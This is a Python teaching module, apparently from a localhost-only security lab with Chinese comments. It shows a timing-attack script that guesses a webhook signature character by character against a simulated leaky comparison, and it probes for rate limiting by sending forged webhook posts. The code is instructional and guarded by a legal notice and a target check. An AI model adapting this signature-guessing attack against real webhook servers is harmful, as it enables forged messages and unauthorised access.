"""【法律提醒】未經授權入侵或干擾別人的電腦系統，在台灣觸犯刑法第 36 章「妨害電腦使用罪」。
這裡的攻擊只能打自己電腦上的練習目標；就算是公司自己的系統，也要先取得書面授權、約定範圍和時間。

時間差猜簽章的攻擊腳本。核心是 crack()：對每個位置，把每個字都試一遍，挑「訊號最大」的那個字。
  真實世界裡的「訊號」是回應時間（對越多字回越慢）；這裡為了在 CI 穩定重現、不碰電腦時鐘，
  用一個「比對」當訊號的替身：會洩漏的比對回報「對到第幾個字」，固定時間的比對只回報「對 / 不對」。
攻擊腳本不知道頻道密鑰，也不知道正確簽章：這兩個只有「比對」（oracle）知道，就像真實世界裡只有伺服器知道。

用法（打 --target 是示範速率限制那一道，只能打本機）：
    uv run python -m app.units.u05_timing_guess_code.attack --target http://127.0.0.1:8051
真的毫秒時間只在本機和 Docker 量、錄進網站；CI 用上面的「比對替身」證明手法，不量真的時間。
"""
import argparse
import statistics
import string
import sys
from collections.abc import Callable

from app.legal import LEGAL_NOTICE
from app.safety.localhost import Unreachable, UnsafeTarget, check_target, safe_client

CHARSET = string.ascii_uppercase + string.ascii_lowercase + string.digits + "+/="  # 65 個 base64 字
WRONG_SIG = "A" * 44  # 打 --target 時用的錯簽章（格式合法但不對）
SIGNATURE_HEADER = "X-Line-Signature"  # pragma: no mutate（HTTP 標頭不分大小寫）
MAX_SENDS = 12  # 打 --target 時最多送幾次（防護版第 10 次就會擋下）
# 攻擊者捏造的假通知：簽章一定不對，伺服器驗章就擋下，根本用不到內容與標頭，改了不影響結果（等效變異）。
FORGED = b'{"events": [{"message": {"text": "forged"}}]}'  # pragma: no mutate（內容用不到）
WRONG_HEADERS = {SIGNATURE_HEADER: WRONG_SIG}  # pragma: no mutate（簽章一定不對）


def common_prefix(a: str, b: str) -> int:
    """a 和 b 從頭開始對到第幾個字（遇到第一個不一樣就停）。"""
    n = 0
    for i in range(min(len(a), len(b))):
        if a[i] != b[i]:
            break
        n += 1
    return n


def leaky_oracle(correct: str) -> Callable[[str], float]:
    """會洩漏的比對：回報「對到第幾個字」（這是漏洞版用回應時間洩漏出來的東西）。"""
    return lambda candidate: common_prefix(candidate, correct)


def consttime_oracle(correct: str) -> Callable[[str], float]:
    """固定時間的比對：只回報「對 / 不對」，不洩漏對到第幾個字。"""
    return lambda candidate: float(len(correct)) if candidate == correct else 0.0


def crack(ask: Callable[[str], float], length: int, repeat: int = 1) -> tuple[str | None, int]:
    """一個字一個字猜。對每個位置，把每個字都試 repeat 次取中位數，挑訊號最大的字；
    如果最大的不只一個（分不出高下），代表比對沒有洩漏訊號，放棄。回傳（猜出的簽章或 None, 一共問了幾次）。"""
    queries = 0
    guess = ""
    for _ in range(length):
        scores = {}
        for c in CHARSET:
            scores[c] = statistics.median(ask(guess + c) for _ in range(repeat))
            queries += repeat
        best = max(CHARSET, key=lambda c: scores[c])
        if list(scores.values()).count(scores[best]) != 1:  # 最高分不是唯一的 → 沒有訊號，猜不下去
            return None, queries
        guess += best
    return guess, queries


def report(correct: str) -> list[str]:
    """用「會洩漏的比對」和「固定時間的比對」各跑一次，示範前者猜得出、後者猜不出。
    correct 是伺服器才知道的正確簽章，這裡由呼叫端（測試／示範）提供給比對，攻擊腳本本身不知道。"""
    # 會洩漏的比對一定猜得出整組簽章、固定時間的比對一定猜不出：這兩件事由規格的猜簽章場景各自驗證，
    # 這裡只回報各問了幾次。
    _, q1 = crack(leaky_oracle(correct), len(correct))
    # 固定時間的比對一定在第一個字就卡住，換什麼祕密、長度都一樣猜不出，所以這一行不做變異測試。
    _, q2 = crack(consttime_oracle(correct), len(correct))  # pragma: no mutate
    return [f"💥 會洩漏的比對：問了 {q1} 次就猜出完整簽章（沒用到頻道密鑰）",
            f"🛡️ 固定時間的比對：問了 {q2} 次都問不出進展，還是猜不出"]


# 簽章一定不對，送出的 body 和標頭內容用不到（驗章就擋），所以這一組參數不做變異測試。
POST_KWARGS = {"content": FORGED, "headers": WRONG_HEADERS}  # pragma: no mutate（內容用不到）


def rate_limit_probe(client) -> str:
    """打 --target：一直送錯簽章，看送到第幾次被擋下（防護版有速率限制，漏洞版沒有）。"""
    for n in range(1, MAX_SENDS + 1):
        reply = client.post("/webhook", **POST_KWARGS)  # pragma: no mutate（body／標頭用不到；路徑由 main 測試顧）
        if reply.status_code == 429:
            return f"🛡️ 猜簽章要送很多次：送到第 {n} 次就被擋下（{reply.json()['訊息']}）"
    return f"💥 猜簽章要送很多次：送了 {MAX_SENDS} 次都沒被擋下（沒有速率限制，可以一直猜）"


def main(argv: list[str] | None = None, out=print) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)  # 練習目標的網址，例如 http://127.0.0.1:8051
    args = ap.parse_args(argv)
    out(LEGAL_NOTICE)
    try:
        check_target(args.target)
    except UnsafeTarget as e:
        out(f"拒絕執行：{e}")
        return 2
    try:
        with safe_client(args.target) as client:
            out(rate_limit_probe(client))
    except Unreachable:
        out(f"連不上練習目標 {args.target}：請先啟動本機練習環境（docker compose up -d）")
        return 3
    return 0


if __name__ == "__main__":
    sys.stdout.reconfigure(encoding="utf-8")  # Windows 的命令列預設不是 UTF-8
    sys.exit(main())
